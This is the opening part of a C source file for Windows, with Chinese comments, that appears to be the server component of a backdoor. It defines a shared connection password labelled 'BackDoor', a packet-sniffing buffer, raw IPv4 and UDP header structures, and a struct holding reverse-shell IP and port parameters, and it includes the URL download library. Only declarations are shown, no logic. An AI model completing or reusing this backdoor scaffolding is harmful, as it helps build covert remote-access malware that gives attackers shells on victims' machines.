#include <winsock2.h>
#include <mstcpip.h>
#include<windows.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <Urlmon.h>

///////////////////////////////////////////////////////////////////////
//宏定义
///////////////////////////////////////////////////////////////////////
//嗅探缓冲区最大长度
#define MAXLENGTH	4096
//连接密码（需与Client.cpp中的PASSWORD保持一致）
#define PWD			"BackDoor-0xQo"


///////////////////////////////////////////////////////////////////////
//网络协议结构体定义
///////////////////////////////////////////////////////////////////////

#pragma pack(push, 1)

//IPv4协议首部结构体
typedef struct ip_hdr
{
	unsigned char	Verlen;		//版本(4bit)首部长度(4bit)
	unsigned char	Tos;		//服务类型
	unsigned short	TotalLen;	//长度
	unsigned short	Ident;		//标识
	unsigned short	Offset;		//标识(4bit)+片偏移(12bit)
	unsigned char	ttl;		//生存时间
	unsigned char	proto;		//协议类型
	unsigned short	checksum;	//首部校验和
	in_addr			SrcIp;		//源IP地址
	in_addr			DestIp;		//目的IP地址
}IP_HEADER;

//UDP协议首部结构体
typedef struct udp_hdr
{
	unsigned short SrcPort;		//源端口
	unsigned short DestPort;	//目的端口
	unsigned short Length;		//长度
	unsigned short Checksum;	//校验和
}UDP_HEADER;

#pragma pack(pop)


///////////////////////////////////////////////////////////////////////
//反弹Shell参数结构体
///////////////////////////////////////////////////////////////////////
struct SH_ARG
{
	char	ip[16];
	char	port[6];
};

